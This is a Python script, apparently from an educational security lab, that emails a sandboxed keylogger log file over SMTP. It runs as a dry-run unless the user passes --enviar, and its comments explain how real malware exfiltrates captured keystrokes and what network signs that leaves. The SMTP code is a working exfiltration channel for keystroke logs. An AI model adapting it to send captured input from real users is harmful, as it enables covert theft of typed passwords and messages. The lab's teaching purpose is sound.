#!/usr/bin/env python3
"""Envio manual do log do keylogger educacional por e-mail (SMTP).

Por padrão o script apenas simula o envio (dry-run). Para enviar de verdade
é preciso passar ``--enviar`` e configurar as credenciais em um arquivo
``.env`` na raiz do projeto (ou em variáveis de ambiente).

O script:
- aceita somente arquivos dentro de ``sandbox/``;
- nunca imprime a senha;
- não agenda execução automática, não se esconde e não persiste;
- existe para demonstrar, em ambiente controlado, como um malware real
  poderia exfiltrar dados e quais sinais isso deixaria na rede.
"""

from __future__ import annotations

import argparse
import os
import smtplib
import ssl
import sys
from email.message import EmailMessage
from pathlib import Path

RAIZ = Path(__file__).resolve().parent.parent
SANDBOX = (RAIZ / "sandbox").resolve()
LOG_PADRAO = SANDBOX / "keylog.txt"
ENV = RAIZ / ".env"
ASSUNTO_PADRAO = "[LAB DIO] Log do keylogger educacional"


def rel(caminho: Path) -> str:
    try:
        return caminho.relative_to(RAIZ).as_posix()
    except ValueError:
        return caminho.as_posix()


def carregar_env() -> None:
    """Carrega .env de forma simples, sem sobrescrever variáveis existentes."""
    if not ENV.exists():
        return
    for linha in ENV.read_text(encoding="utf-8").splitlines():
        linha = linha.strip()
        if not linha or linha.startswith("#") or "=" not in linha:
            continue
        chave, valor = linha.split("=", 1)
        chave = chave.strip()
        valor = valor.strip().strip('"').strip("'")
        if chave:
            os.environ.setdefault(chave, valor)


def validar_arquivo(caminho: Path) -> Path:
    resolvido = caminho.resolve()
    if resolvido != SANDBOX and SANDBOX not in resolvido.parents:
        raise RuntimeError("O anexo precisa estar dentro de sandbox/.")
    if not resolvido.is_file():
        raise RuntimeError(
            f"Arquivo de log não encontrado: {rel(resolvido)}. "
            "Gere-o com o keylogger educacional."
        )
    return resolvido


def ler_config() -> dict[str, object]:
    host = os.getenv("SMTP_HOST", "").strip()
    porta_texto = os.getenv("SMTP_PORT", "587").strip()
    usuario = os.getenv("SMTP_USER", "").strip()
    senha = os.getenv("SMTP_PASS", "")
    destino = os.getenv("EMAIL_DESTINO", "").strip()
    remetente = os.getenv("EMAIL_REMETENTE", "").strip() or usuario

    faltando = [
        nome
        for nome, valor in (
            ("SMTP_HOST", host),
            ("SMTP_USER", usuario),
            ("SMTP_PASS", senha),
            ("EMAIL_DESTINO", destino),
        )
        if not valor
    ]
    if faltando:
        raise RuntimeError(
            "Configuração ausente: "
            + ", ".join(faltando)
            + ". Copie .env.example para .env e preencha os valores."
        )

    try:
        porta = int(porta_texto)
    except ValueError as exc:
        raise RuntimeError("SMTP_PORT precisa ser um número inteiro.") from exc

    return {
        "host": host,
        "porta": porta,
        "usuario": usuario,
        "senha": senha,
        "destino": destino,
        "remetente": remetente,
    }


def montar_mensagem(
    arquivo: Path, config: dict[str, object], assunto: str
) -> EmailMessage:
    tamanho = arquivo.stat().st_size
    corpo = f"""Olá,

Este e-mail foi gerado pelo laboratório educacional do Desafio DIO.

Anexo: {arquivo.name} ({tamanho} bytes)
Origem: {rel(arquivo)}

O arquivo contém teclas digitadas apenas na janela do keylogger
educacional, usando dados fictícios. O envio foi iniciado manualmente
pelo operador do laboratório.

Em um ataque real, a exfiltração seria silenciosa e automatizada, e o
tráfego poderia sair pela porta 587/465 (SMTP), 443 (HTTPS) ou DNS.
Por isso, monitorar tráfego de saída e revisar processos desconhecidos
é tão importante.

— Laboratório DIO (uso exclusivamente educacional)
"""
    mensagem = EmailMessage()
    mensagem["Subject"] = assunto
    mensagem["From"] = str(config["remetente"])
    mensagem["To"] = str(config["destino"])
    mensagem.set_content(corpo)
    mensagem.add_attachment(
        arquivo.read_bytes(),
        maintype="text",
        subtype="plain",
        filename=arquivo.name,
    )
    return mensagem


def enviar_log(
    caminho: Path = LOG_PADRAO,
    *,
    confirmar: bool = False,
    assunto: str = ASSUNTO_PADRAO,
) -> None:
    """Simula (padrão) ou envia o log por SMTP quando ``confirmar=True``."""
    carregar_env()
    arquivo = validar_arquivo(caminho)
    config = ler_config()
    mensagem = montar_mensagem(arquivo, config, assunto)

    usuario = str(config["usuario"])
    usuario_mascarado = usuario[:3] + "***" if len(usuario) > 3 else "***"
    print("Configuração SMTP")
    print(f"  Servidor: {config['host']}:{config['porta']}")
    print(f"  Usuário:  {usuario_mascarado}")
    print(f"  Destino:  {config['destino']}")
    print(f"  Anexo:    {rel(arquivo)} ({arquivo.stat().st_size} bytes)")

    if not confirmar:
        print("\n[dry-run] Nenhum e-mail será enviado.")
        print(f"  Assunto: {assunto}")
        print("  --- corpo da mensagem ---")
        corpo = mensagem.get_body(preferencelist=("plain",))
        texto = corpo.get_content() if corpo is not None else ""
        for linha in texto.rstrip().splitlines():
            print(f"  | {linha}")
        print("  --- prévia do log (primeiras 15 linhas) ---")
        linhas = arquivo.read_text(encoding="utf-8", errors="replace").splitlines()
        for linha in linhas[:15]:
            print(f"  | {linha}")
        if len(linhas) > 15:
            print(f"  | ... ({len(linhas) - 15} linha(s) omitida(s))")
        print("\nPara enviar de verdade, use --enviar (requer credenciais válidas).")
        return

    contexto = ssl.create_default_context()
    porta = int(config["porta"])
    host = str(config["host"])

    if porta == 465:
        with smtplib.SMTP_SSL(host, porta, context=contexto, timeout=30) as smtp:
            smtp.login(str(config["usuario"]), str(config["senha"]))
            smtp.send_message(mensagem)
    else:
        with smtplib.SMTP(host, porta, timeout=30) as smtp:
            smtp.ehlo()
            smtp.starttls(context=contexto)
            smtp.ehlo()
            smtp.login(str(config["usuario"]), str(config["senha"]))
            smtp.send_message(mensagem)

    print(f"\n[ok] Log enviado para {config['destino']}.")


def main() -> int:
    parser = argparse.ArgumentParser(
        description=(
            "Envia (ou apenas simula o envio de) sandbox/keylog.txt por SMTP."
        )
    )
    parser.add_argument(
        "--arquivo",
        type=Path,
        default=LOG_PADRAO,
        help="Arquivo dentro de sandbox/ (padrão: sandbox/keylog.txt).",
    )
    parser.add_argument("--assunto", default=ASSUNTO_PADRAO, help="Assunto do e-mail.")
    grupo = parser.add_mutually_exclusive_group()
    grupo.add_argument(
        "--dry-run",
        action="store_true",
        help="Apenas mostra o que seria enviado (padrão).",
    )
    grupo.add_argument(
        "--enviar",
        action="store_true",
        help="Envia o e-mail de verdade usando as credenciais configuradas.",
    )
    args = parser.parse_args()

    try:
        enviar_log(args.arquivo, confirmar=args.enviar, assunto=args.assunto)
    except (RuntimeError, OSError, smtplib.SMTPException) as exc:
        print(f"[erro] {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
